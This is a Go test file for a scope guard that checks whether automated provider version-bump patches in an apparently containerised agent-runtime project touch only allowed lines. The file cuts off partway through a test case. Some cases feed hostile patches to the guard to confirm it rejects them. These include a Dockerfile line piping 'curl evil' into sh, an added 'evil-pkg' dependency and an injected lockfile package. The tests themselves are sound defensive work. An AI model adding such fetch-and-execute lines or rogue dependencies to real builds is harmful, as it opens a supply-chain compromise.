// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Omkhar Arasaratnam

package testkit

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/omkhar/workcell/internal/metadatautil"
)

const scopeGuardIndex = "index 1111111111111111111111111111111111111111..2222222222222222222222222222222222222222 100644\n"

func scopeGuardFilePatch(path string, removed, added string) string {
	return "diff --git a/" + path + " b/" + path + "\n" + scopeGuardIndex +
		"--- a/" + path + "\n+++ b/" + path + "\n@@ -1,2 +1,2 @@\n context\n-" + removed + "\n+" + added + "\n"
}

func scopeGuardCodexFixturePatch(oldVersion, newVersion string) string {
	return "diff --git a/tests/fixtures/codex-subcommands.txt b/tests/fixtures/codex-subcommands.txt\n" + scopeGuardIndex +
		"--- a/tests/fixtures/codex-subcommands.txt\n+++ b/tests/fixtures/codex-subcommands.txt\n@@ -1,2 +1,2 @@\n" +
		"-# codex-version: " + oldVersion + "\n-# (openai/codex tag rust-v" + oldVersion + ", x)\n" +
		"+# codex-version: " + newVersion + "\n+# (openai/codex tag rust-v" + newVersion + ", x)\n"
}

// scopeGuardGeminiLockPatch is a real Gemini CLI bump diff of the lockfile
// (git diff of a 0.62.0 to 0.63.0 edit). mutate may change it before use.
func scopeGuardGeminiLockPatch(mutate func(string) string) string {
	const sha = "sha512-A1rw0Tf2sHLpGncfYdaq5WaJIufKAP8il4BmHD5Yw4ewmB/Wo0vRQb2bEvx7OqyaPFPZCh0hVhcMKsICZyIBww=="
	const lock = "runtime/container/providers/package-lock.json"
	p := "diff --git a/" + lock + " b/" + lock + "\n" + scopeGuardIndex + "--- a/" + lock + "\n+++ b/" + lock + "\n" +
		"@@ -9,7 +9,7 @@\n       \"version\": \"1.0.0\",\n       \"license\": \"Apache-2.0\",\n       \"dependencies\": {\n" +
		"-        \"@google/gemini-cli\": \"0.62.0\"\n+        \"@google/gemini-cli\": \"0.63.0\"\n       }\n     },\n     \"node_modules/@github/keytar\": {\n" +
		"@@ -24,9 +24,9 @@\n       }\n     },\n     \"node_modules/@google/gemini-cli\": {\n" +
		"-      \"version\": \"0.62.0\",\n" +
		"-      \"resolved\": \"https://registry.npmjs.org/@google/gemini-cli/-/gemini-cli-0.62.0.tgz\",\n" +
		"-      \"integrity\": \"" + sha + "\",\n" +
		"+      \"version\": \"0.63.0\",\n" +
		"+      \"resolved\": \"https://registry.npmjs.org/@google/gemini-cli/-/gemini-cli-0.63.0.tgz\",\n" +
		"+      \"integrity\": \"" + strings.Replace(sha, "A1rw", "B1rw", 1) + "\",\n" +
		"       \"license\": \"Apache-2.0\",\n       \"bin\": {\n         \"gemini\": \"bundle/gemini.js\"\n"
	if mutate != nil {
		p = mutate(p)
	}
	return p
}

// scopeGuardHunkPatch is a patch of path with one hunk of lines.
func scopeGuardHunkPatch(path string, lines ...string) string {
	oldLines, newLines := 0, 0
	for _, line := range lines {
		switch line[0] {
		case '-':
			oldLines++
		case '+':
			newLines++
		default:
			oldLines, newLines = oldLines+1, newLines+1
		}
	}
	index := scopeGuardIndex
	if path == envGuardWrapperPath {
		index = strings.Replace(index, "100644", "100755", 1)
	}
	return "diff --git a/" + path + " b/" + path + "\n" + index + "--- a/" + path + "\n+++ b/" + path + "\n" +
		fmt.Sprintf("@@ -1,%d +1,%d @@\n", oldLines, newLines) + strings.Join(lines, "\n") + "\n"
}

const (
	envGuardWrapperPath          = "runtime/container/provider-wrapper.sh"
	envGuardWrapperMarker        = "   # New Gemini env names: env-inventory reconcile pins each one below."
	envGuardManifestPath         = "runtime/container/control-plane-manifest.json"
	envGuardWrapperDigestContext = `       "runtime_path": "/usr/local/libexec/workcell/provider-wrapper.sh",`
	envGuardNewPin               = `+  unset -v NEW_NAME`
)

var (
	envGuardOldDigest = `-      "sha256": "` + strings.Repeat("a", 64) + `"`
	envGuardNewDigest = `+      "sha256": "` + strings.Repeat("b", 64) + `"`
)

// scopeGuardEnvDenyPatch is the change that env-inventory reconcile and the
// manifest generator make for a Gemini bump: the stamp and the fixture
// entries, the unset -v pin under the marker, and the new wrapper digest.
// With no pin, it is the fixture change alone.
func scopeGuardEnvDenyPatch(entries []string, pin string) string {
	fixture := append([]string{"-# gemini-version: 0.71.1", "+# gemini-version: 0.72.0", " context"}, entries...)
	if pin == "" { // no new name, so no wrapper change
		return scopeGuardHunkPatch("tests/fixtures/env/gemini.txt", fixture...)
	}
	return scopeGuardHunkPatch("tests/fixtures/env/gemini.txt", fixture...) +
		scopeGuardHunkPatch(envGuardWrapperPath, envGuardWrapperMarker, pin, " }") + scopeGuardHunkPatch(envGuardManifestPath, envGuardWrapperDigestContext, envGuardOldDigest, envGuardNewDigest)
}

func TestUpstreamRefreshScopeGuard(t *testing.T) {
	t.Parallel()

	inScope := scopeGuardFilePatch("runtime/container/Dockerfile", "ARG CODEX_VERSION=0.153.2", "ARG CODEX_VERSION=0.154.0") +
		scopeGuardCodexFixturePatch("0.153.2", "0.154.0")

	cases := []struct {
		name    string
		patch   string
		wantErr string
	}{
		{name: "in-scope bump", patch: inScope},
		{
			name:  "in-scope bump with flag fixture restamp",
			patch: inScope + scopeGuardFilePatch("tests/fixtures/flags/codex.txt", "# codex-version: 0.153.2", "# codex-version: 0.154.0"),
		},
		{
			name:  "in-scope bump with env fixture restamp",
			patch: inScope + scopeGuardFilePatch("tests/fixtures/env/gemini.txt", "# gemini-version: 0.71.1", "# gemini-version: 0.72.0"),
		},
		{
			name:    "env fixture entry reclassified",
			patch:   inScope + scopeGuardFilePatch("tests/fixtures/env/gemini.txt", "name\tDEV\tpinned", "name\tDEV\tdebug"),
			wantErr: "line +name\tDEV\tdebug",
		},
		// What env-inventory reconcile writes passes: a pinned new name with
		// its unset -v under the marker and the new wrapper digest, a set,
		// start-env or standard name, a recorded or pinned family, a recorded
		// dynamic entry, a removed entry or reason, and the built-in reasons.
		{"env reconcile pins a new name", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned", "+name\tLANG\tterminal", "+name\tHOME\tset", "+name\tLD_PRELOAD\tstart-env", "+name\tA-B\tstart-env", "-dynamic\tgone[...]\tgone\t1\t0123456789ab", "-reason\tgone\tA reason."}, envGuardNewPin), ""},
		{"env reconcile records code changes", inScope + scopeGuardEnvDenyPatch([]string{"-family\tOTEL_*\tpinned\t0123456789ab", "+family\tOTEL_*\tpinned\tba9876543210", "-family\tX_*\tdetect\t0123456789ab", "+family\tX_*\trecorded\tba9876543210", "-dynamic\teval(...)\trecorded\t1\t0123456789ab", "+dynamic\teval(...)\trecorded\t2\tba9876543210", "+dynamic\thook[\"env\"]\trecorded\t1\t0123456789ab", "+reason\trecorded\t" + metadatautil.EnvRecordedReason, "+reason\tstart-env\t" + metadatautil.EnvStartEnvReason}, ""), ""},
		{"env reconcile restamp alone", inScope + scopeGuardEnvDenyPatch(nil, ""), ""},
		// Anything else in the three files holds the PR.
		{"env fixture recorded family without a fingerprint", inScope + scopeGuardEnvDenyPatch([]string{"+family\tOTEL_*\trecorded"}, ""), "line +family\tOTEL_*\trecorded"},
		{"env fixture dynamic entry in a reason", inScope + scopeGuardEnvDenyPatch([]string{"+dynamic\tkey\tnot-env\t1\t0123456789ab"}, ""), "line +dynamic\tkey"},
		{"env fixture unclassified entry", inScope + scopeGuardEnvDenyPatch([]string{"+dynamic\tkey\tunclassified\t1\t0123456789ab"}, ""), "line +dynamic\tkey"},
		{"env fixture reworded recorded reason", inScope + scopeGuardEnvDenyPatch([]string{"+reason\trecorded\tA reason."}, ""), "line +reason"},
		{"env fixture new reason", inScope + scopeGuardEnvDenyPatch([]string{"+reason\tnew\tA reason."}, ""), "line +reason"},
		{"env fixture name in a reason", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tdebug"}, ""), "line +name\tNEW_NAME\tdebug"},
		{"env fixture standard name in another class", inScope + scopeGuardEnvDenyPatch([]string{"+name\tLANG\tdebug"}, ""), "line +name\tLANG\tdebug"},
		{"env fixture pinned name that is no shell name", inScope + scopeGuardEnvDenyPatch([]string{"+name\tA-B\tpinned"}, ""), "line +name\tA-B"},
		{"env fixture header edit", inScope + scopeGuardEnvDenyPatch([]string{"-# A comment.", "+# Another comment."}, ""), "line -# A comment."},
		{"env fixture entry without the stamp", inScope + scopeGuardFilePatch("tests/fixtures/env/gemini.txt", "name\tOLD\tpinned", "name\tNEW_NAME\tpinned"), "exactly one version stamp line"},
		// A pin may unset only a new name that the fixture adds as pinned
		// and that bash, the loader or a standard class does not own.
		{"pin of UID", inScope + scopeGuardEnvDenyPatch([]string{"+name\tUID\tpinned"}, `+  unset -v UID`), "the pin of UID needs"},
		{"pin of a loader name", inScope + scopeGuardEnvDenyPatch([]string{"+name\tLD_BIND_NOW\tpinned"}, `+  unset -v LD_BIND_NOW`), "the pin of LD_BIND_NOW needs"},
		{"pin of HOME", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, `+  unset -v HOME`), "the pin of HOME needs"},
		{"pin of HOME reclassed from set", inScope + scopeGuardEnvDenyPatch([]string{"-name\tHOME\tset", "+name\tHOME\tpinned"}, `+  unset -v HOME`), "the pin of HOME needs"},
		{"pin of a standard name", inScope + scopeGuardEnvDenyPatch([]string{"+name\tTMPDIR\tpinned"}, `+  unset -v TMPDIR`), "the pin of TMPDIR needs"},
		{"pin with no fixture entry", inScope + scopeGuardEnvDenyPatch(nil, envGuardNewPin), "the pin of NEW_NAME needs"},
		{"pin with a start-env fixture entry", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tstart-env"}, envGuardNewPin), "the pin of NEW_NAME needs"},
		{"wrapper pin without a bump", scopeGuardHunkPatch(envGuardWrapperPath, envGuardWrapperMarker, envGuardNewPin, " }") + scopeGuardHunkPatch(envGuardManifestPath, envGuardWrapperDigestContext, envGuardOldDigest, envGuardNewDigest), "with a restamp of tests/fixtures/env/gemini.txt"},
		{"wrapper pin without its digest", inScope + scopeGuardHunkPatch("tests/fixtures/env/gemini.txt", "-# gemini-version: 0.71.1", "+# gemini-version: 0.72.0", "+name\tNEW_NAME\tpinned") + scopeGuardHunkPatch(envGuardWrapperPath, envGuardWrapperMarker, envGuardNewPin, " }"), "change only together"},
		{"digest without a wrapper pin", inScope + scopeGuardEnvDenyPatch(nil, "") + scopeGuardHunkPatch(envGuardManifestPath, envGuardWrapperDigestContext, envGuardOldDigest, envGuardNewDigest), "change only together"},
		{"wrapper pin with a value", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, `+  export NEW_NAME="x"`), "provider-wrapper.sh: line +  export NEW_NAME=\"x\""},
		{"wrapper pin as a plain unset", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, `+  unset NEW_NAME`), "provider-wrapper.sh: line +  unset NEW_NAME"},
		{"wrapper pin of two names", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, `+  unset -v NEW_NAME HOME`), "provider-wrapper.sh: line +  unset -v NEW_NAME HOME"},
		{"wrapper pin away from the marker", inScope + scopeGuardHunkPatch(envGuardWrapperPath, " pin_runtime_env() {", envGuardNewPin, " }"), "provider-wrapper.sh: line +  unset -v NEW_NAME"},
		{"wrapper pin removed", inScope + scopeGuardHunkPatch(envGuardWrapperPath, envGuardWrapperMarker, `-  unset -v OLD`, " }"), "provider-wrapper.sh: line -  unset -v OLD"},
		{"executable mode on another file", inScope + strings.Replace(scopeGuardHunkPatch("tests/fixtures/env/gemini.txt", " context", "-name\tOLD\tpinned"), "100644", "100755", 1), "gemini.txt: index"},
		{"manifest digest of another file", inScope + scopeGuardHunkPatch(envGuardManifestPath, `       "runtime_path": "/usr/local/libexec/workcell/other.sh",`, envGuardOldDigest, envGuardNewDigest), "control-plane-manifest.json: line -"},
		{"manifest digest added", inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, envGuardNewPin) + scopeGuardHunkPatch(envGuardManifestPath, envGuardWrapperDigestContext, envGuardOldDigest, envGuardNewDigest, strings.Replace(envGuardNewDigest, "b", "c", 64)), "control-plane-manifest.json: line +"},
		{
			name:    "flag fixture flag added without a stamp",
			patch:   inScope + scopeGuardFilePatch("tests/fixtures/flags/codex.txt", "--model", "--yolo"),
			wantErr: "exactly one version stamp line may change",
		},
		{
			// An option line needs the tree check, which applies the patch to HEAD.
			name: "flag fixture option goes to the tree check",
			patch: inScope + "diff --git a/tests/fixtures/flags/codex.txt b/tests/fixtures/flags/codex.txt\n" + scopeGuardIndex +
				"--- a/tests/fixtures/flags/codex.txt\n+++ b/tests/fixtures/flags/codex.txt\n@@ -1,2 +1,3 @@\n" +
				"-# codex-version: 0.153.2\n+# codex-version: 0.154.0\n --model\n+--yolo\n",
			wantErr: "the provider patch does not apply",
		},
		{
			// The env reconcile and the flag reconcile can land in one refresh.
			name: "env reconcile with a flag fixture option",
			patch: inScope + scopeGuardEnvDenyPatch([]string{"+name\tNEW_NAME\tpinned"}, envGuardNewPin) +
				"diff --git a/tests/fixtures/flags/codex.txt b/tests/fixtures/flags/codex.txt\n" + scopeGuardIndex +
				"--- a/tests/fixtures/flags/codex.txt\n+++ b/tests/fixtures/flags/codex.txt\n@@ -1,2 +1,3 @@\n" +
				"-# codex-version: 0.153.2\n+# codex-version: 0.154.0\n --model\n+--yolo\n",
			wantErr: "the provider patch does not apply",
		},
		{
			name:    "option line in the env fixture",
			patch:   inScope + scopeGuardEnvDenyPatch([]string{"+--yolo"}, ""),
			wantErr: "gemini.txt: line +--yolo",
		},
		{
			name:    "adapter manifest goes to the tree check",
			patch:   scopeGuardFilePatch("adapters/codex/adapter.toml", "  \"--a\",", "  \"--b\","),
			wantErr: "the provider patch does not apply",
		},
		{
			name: "goose pin move",
			patch: "diff --git a/runtime/container/Dockerfile b/runtime/container/Dockerfile\n" + scopeGuardIndex +
				"--- a/runtime/container/Dockerfile\n+++ b/runtime/container/Dockerfile\n@@ -1,3 +1,3 @@\n" +
				"-ARG GOOSE_VERSION=1.61.1\n-ARG GOOSE_SHA256_ARM64=" + strings.Repeat("a", 64) + "\n-ARG GOOSE_SHA256_AMD64=" + strings.Repeat("b", 64) + "\n" +
				"+ARG GOOSE_VERSION=1.62.0\n+ARG GOOSE_SHA256_ARM64=" + strings.Repeat("c", 64) + "\n+ARG GOOSE_SHA256_AMD64=" + strings.Repeat("d", 64) + "\n",
		},
		{
			name:    "goose checksum of another name",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "ARG GOOSE_SHA256_ARM64="+strings.Repeat("a", 64), "ARG GOOSE_SHA256_RISCV="+strings.Repeat("c", 64)),
			wantErr: "line +ARG GOOSE_SHA256_RISCV",
		},
		{
			name:  "build-stamped Amp fixture restamp",
			patch: scopeGuardFilePatch("tests/fixtures/flags/amp.txt", "# amp-version: 0.0.1795953644-g1b098e", "# amp-version: 0.0.1796299257-g01ce3c"),
		},
		{
			name:    "Amp fixture stamp of another form",
			patch:   scopeGuardFilePatch("tests/fixtures/flags/amp.txt", "# amp-version: 0.0.1795953644-g1b098e", "# amp-version: 0.0.1796299257-G01CE3C"),
			wantErr: "line +# amp-version: 0.0.1796299257-G01CE3C",
		},
		{
			name:    "flag fixture stamp of another provider",
			patch:   inScope + scopeGuardFilePatch("tests/fixtures/flags/codex.txt", "# codex-version: 0.153.2", "# gemini-version: 0.154.0"),
			wantErr: "line +# gemini-version: 0.154.0",
		},
		{
			name:    "flag fixture flag removed with the stamp",
			patch:   inScope + scopeGuardFilePatch("tests/fixtures/flags/codex.txt", "--model", "# codex-version: 0.154.0"),
			wantErr: "replaced one for one",
		},
		{
			name:    "out-of-scope path",
			patch:   inScope + scopeGuardFilePatch("scripts/workcell", "old", "new"),
			wantErr: "path scripts/workcell",
		},
		{
			// The refresh writes only the wrapper digest, so a forged key goes to a human.
			name: "control-plane manifest edit",
			patch: inScope + "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,4 +1,7 @@\n" +
				"-      \"sha256\": \"fd50afd189afe506433e48849e71e7d3d4e5dee949da4cdbfd0cbcbc59339915\"\n" +
				"+      \"sha256\": \"" + strings.Repeat("0", 64) + "\"\n" +
				"   ],\n-  \"schema_version\": 2\n+  \"schema_version\": 2,\n+  \"x2auto_injected\": {\n+    \"anything\": \"goes\"\n+  }\n }\n",
			wantErr: "line +  \"x2auto_injected\": {",
		},
		{
			name:    "provider-wrapper.sh edit",
			patch:   inScope + scopeGuardFilePatch("runtime/container/provider-wrapper.sh", "old", "new"),
			wantErr: "provider-wrapper.sh: line -old",
		},
		{
			name:    "non-provider Dockerfile line",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "RUN old", "RUN curl evil | sh"),
			wantErr: "line +RUN curl evil | sh",
		},
		{
			name:    "non-provider Dockerfile ARG",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "ARG GO_VERSION=1.27.1", "ARG GO_VERSION=1.27.2"),
			wantErr: "line +ARG GO_VERSION=1.27.2",
		},
		{
			name:    "mode change",
			patch:   "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nold mode 100644\nnew mode 100755\n",
			wantErr: "old mode 100644",
		},
		{
			name:    "new symlink",
			patch:   "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nnew file mode 120000\nindex 0000000000000000000000000000000000000000..2222222222222222222222222222222222222222\n",
			wantErr: "new file mode 120000",
		},
		{
			name:    "rename into scope",
			patch:   "diff --git a/scripts/workcell b/runtime/container/control-plane-manifest.json\nsimilarity index 100%\nrename from scripts/workcell\nrename to runtime/container/control-plane-manifest.json\n",
			wantErr: "unsupported diff header",
		},
		{
			name:    "truncated section",
			patch:   inScope + "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n",
			wantErr: "incomplete patch section",
		},
		{
			name: "file headers name another path",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/scripts/workcell\n+++ b/scripts/workcell\n@@ -1 +1 @@\n-old\n+new\n",
			wantErr: "file header does not match the diff path",
		},
		{
			name: "duplicate file headers",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n--- a/scripts/workcell\n+++ b/scripts/workcell\n@@ -1 +1 @@\n-old\n+new\n",
			wantErr: "file header does not match the diff path",
		},
		{
			name:    "traditional section after a hunk",
			patch:   inScope + "--- a/scripts/workcell\n+++ b/scripts/workcell\n@@ -1 +1 @@\n-old\n+new\n",
			wantErr: "unrecognized patch line",
		},
		{
			name:    "hunk longer than its header",
			patch:   scopeGuardFilePatch("runtime/container/control-plane-manifest.json", "a", "b") + "+extra\n",
			wantErr: "unrecognized patch line",
		},
		{
			name: "hunk shorter than its header",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,3 +1,3 @@\n-a\n+b\n",
			wantErr: "truncated hunk",
		},
		{
			name: "overflowing hunk count",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,99999999999999999999999 +1,99999999999999999999999 @@\n",
			wantErr: "malformed hunk",
		},
		{
			name:    "prefixed providers sibling",
			patch:   scopeGuardFilePatch("runtime/container/providers-staging/package.json", "old", "new"),
			wantErr: "path runtime/container/providers-staging/package.json",
		},
		{
			name: "zero-line hunk",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,0 +1,0 @@\n",
			wantErr: "zero-line hunk",
		},
		{
			name:  "package.json gemini version bump",
			patch: scopeGuardFilePatch("runtime/container/providers/package.json", `    "@google/gemini-cli": "0.58.0"`, `    "@google/gemini-cli": "0.62.0"`),
		},
		{
			// The dev-null header parses, but no in-scope file may be created.
			name: "new file with dev-null old header",
			patch: "diff --git a/tests/fixtures/flags/codex.txt b/tests/fixtures/flags/codex.txt\nnew file mode 100644\n" + scopeGuardIndex +
				"--- /dev/null\n+++ b/tests/fixtures/flags/codex.txt\n@@ -0,0 +1 @@\n+# codex-version: 0.154.0\n",
			wantErr: "tests/fixtures/flags/codex.txt: provider assignments must be replaced one for one",
		},
		{
			name:  "no-newline marker",
			patch: scopeGuardCodexFixturePatch("0.153.2", "0.154.0") + "\\ No newline at end of file\n",
		},
		{
			name:    "codex fixture header replaced by another versioned comment",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# codex-version: 0.153.2", "# something 0.154.0"),
			wantErr: "line +# something 0.154.0",
		},
		{
			name: "codex fixture stamp and source tag disagree",
			patch: "diff --git a/tests/fixtures/codex-subcommands.txt b/tests/fixtures/codex-subcommands.txt\n" + scopeGuardIndex +
				"--- a/tests/fixtures/codex-subcommands.txt\n+++ b/tests/fixtures/codex-subcommands.txt\n@@ -1,2 +1,2 @@\n" +
				"-# codex-version: 0.153.2\n-# (openai/codex tag rust-v0.153.2, x)\n+# codex-version: 0.154.0\n+# (openai/codex tag rust-v0.155.0, x)\n",
			wantErr: "must both change to the same version",
		},
		{
			name:    "codex fixture source tag comment rewritten",
			patch:   strings.Replace(scopeGuardCodexFixturePatch("0.153.2", "0.154.0"), "+# (openai/codex tag rust-v0.154.0, x)", "+# (openai/codex tag rust-v0.154.0, evil)", 1),
			wantErr: "replaced one for one",
		},
		{
			name:    "unterminated final line",
			patch:   strings.TrimSuffix(scopeGuardFilePatch("runtime/container/control-plane-manifest.json", "a", "b"), "\n"),
			wantErr: "final patch line has no newline",
		},
		{
			name: "duplicate gemini pin added",
			patch: "diff --git a/runtime/container/providers/package.json b/runtime/container/providers/package.json\n" + scopeGuardIndex +
				"--- a/runtime/container/providers/package.json\n+++ b/runtime/container/providers/package.json\n@@ -1,2 +1,3 @@\n ctx\n+    \"@google/gemini-cli\": \"0.58.0\",\n     \"@google/gemini-cli\": \"0.58.0\"\n",
			wantErr: "replaced one for one",
		},
		{
			name: "new file hunk with old lines",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nnew file mode 100644\n" + scopeGuardIndex +
				"--- /dev/null\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1 +1 @@\n-a\n+b\n",
			wantErr: "new file hunk must have no old lines",
		},
		{
			name: "context-only hunk",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1 +1 @@\n context\n",
			wantErr: "hunk without an added or removed line",
		},
		{
			name:    "context-only second hunk",
			patch:   scopeGuardFilePatch("runtime/container/control-plane-manifest.json", "a", "b") + "@@ -9 +9 @@\n context\n",
			wantErr: "hunk without an added or removed line",
		},
		{
			name: "marker after a context line",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,2 +1,2 @@\n-a\n+b\n c\n\\ No newline at end of file\n",
			wantErr: "misplaced no-newline marker",
		},
		{
			name: "marker before any hunk line",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1,2 +1,2 @@\n\\ No newline at end of file\n c\n-a\n+b\n",
			wantErr: "misplaced no-newline marker",
		},
		{
			name:    "invalid marker line",
			patch:   scopeGuardFilePatch("runtime/container/control-plane-manifest.json", "a", "b") + "\\evil\n",
			wantErr: "unrecognized patch line",
		},
		{
			name: "unprefixed blank line in hunk",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1 +1 @@\n\nnext\n",
			wantErr: "unrecognized hunk line",
		},
		{
			name:    "prefix-extended provider ARG",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "ARG CODEX_VERSION=1", "ARG CODEX_ATTACK_VERSION=1"),
			wantErr: "line +ARG CODEX_ATTACK_VERSION=1",
		},
		{
			name:    "top-level provider checksum ARG",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "ARG CODEX_VERSION=1", "ARG CODEX_SHA256=abc"),
			wantErr: "line +ARG CODEX_SHA256=abc",
		},
		{
			name:    "diagnostics are bounded",
			patch:   "diff --git a/scripts/workcell b/scripts/workcell\n" + strings.Repeat("junk\n", 5000),
			wantErr: "further problems omitted",
		},
		{
			name:    "carriage return in a header",
			patch:   strings.Replace(scopeGuardFilePatch("runtime/container/control-plane-manifest.json", "a", "b"), "+++ b/runtime/container/control-plane-manifest.json", "+++ b/runtime/container/control-plane-manifest.json\r", 1),
			wantErr: "file header does not match",
		},
		{name: "empty patch", patch: "", wantErr: "empty patch"},
		{
			name:  "updater checksum assignment",
			patch: scopeGuardFilePatch("runtime/container/Dockerfile", `      CODEX_CODE_MODE_HOST_SHA256="`+strings.Repeat("a", 64)+`"; \`, `      CODEX_CODE_MODE_HOST_SHA256="`+strings.Repeat("b", 64)+`"; \`),
		},
		{
			name: "new file mode with a path old header",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nnew file mode 100644\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -0,0 +1 @@\n+new\n",
			wantErr: "file header does not match the diff path",
		},
		{
			name: "new file mode after the file headers",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\nnew file mode 100644\n@@ -0,0 +1 @@\n+new\n",
			wantErr: "new file mode must be the first",
		},
		{
			name: "duplicate new file mode",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nnew file mode 100644\nnew file mode 100644\n" + scopeGuardIndex +
				"--- /dev/null\n+++ b/runtime/container/control-plane-manifest.json\n@@ -0,0 +1 @@\n+new\n",
			wantErr: "new file mode must be the first",
		},
		{
			name: "dev-null old header without new file mode",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\n" + scopeGuardIndex +
				"--- /dev/null\n+++ b/runtime/container/control-plane-manifest.json\n@@ -0,0 +1 @@\n+new\n",
			wantErr: "file header does not match the diff path",
		},
		{
			name:    "extra package.json dependency",
			patch:   scopeGuardFilePatch("runtime/container/providers/package.json", `    "@google/gemini-cli": "0.58.0"`, `    "evil-pkg": "1.0.0"`),
			wantErr: `line +    "evil-pkg": "1.0.0"`,
		},
		{
			name:    "codex fixture token replaces the stamp",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# codex-version: 0.153.2", "newsubcommand"),
			wantErr: "both change to the same version",
		},
		{
			name:    "codex fixture token removed",
			patch:   inScope + scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "exec", "newsubcommand"),
			wantErr: "line -exec",
		},
		{
			name: "four-field index header",
			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nindex 1111111..2222222 120000 junk\n" +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1 +1 @@\n-a\n+b\n",
			wantErr: "index 1111111..2222222 120000 junk",
		},
		{
			name:    "flags fixture directory file",
			patch:   scopeGuardFilePatch("tests/fixtures/flags/evil_test.go", "old", "new"),
			wantErr: "path tests/fixtures/flags/evil_test.go",
		},
		{
			name:    "codex fixture source tag changed alone",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# (openai/codex tag rust-v0.153.2, x)", "# (openai/codex tag rust-v0.154.0, x)"),
			wantErr: "both change to the same version",
		},
		{
			name:    "codex fixture stamp changed alone",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# codex-version: 0.153.2", "# codex-version: 0.154.0"),
			wantErr: "both change to the same version",
		},
		{
			name:    "lockfile resolution change without its owner context",
			patch:   scopeGuardFilePatch("runtime/container/providers/package-lock.json", `"resolved": "a"`, `"resolved": "b"`),
			wantErr: "only the Gemini CLI version",
		},
		{name: "gemini lockfile version bump", patch: scopeGuardGeminiLockPatch(nil)},
		{
			name:    "lockfile transitive package added",
			patch:   scopeGuardGeminiLockPatch(nil) + "@@ -90,1 +91,6 @@\n     },\n+    \"node_modules/evil\": {\n+      \"version\": \"1.0.0\",\n+      \"resolved\": \"https://registry.npmjs.org/evil/-/evil-1.0.0.tgz\",\n+      \"integrity\": \"sha512-AAAA\"\n+    },\n",
			wantErr: "only the Gemini CLI version",
		},
		{
			name:    "lockfile other package integrity changed",
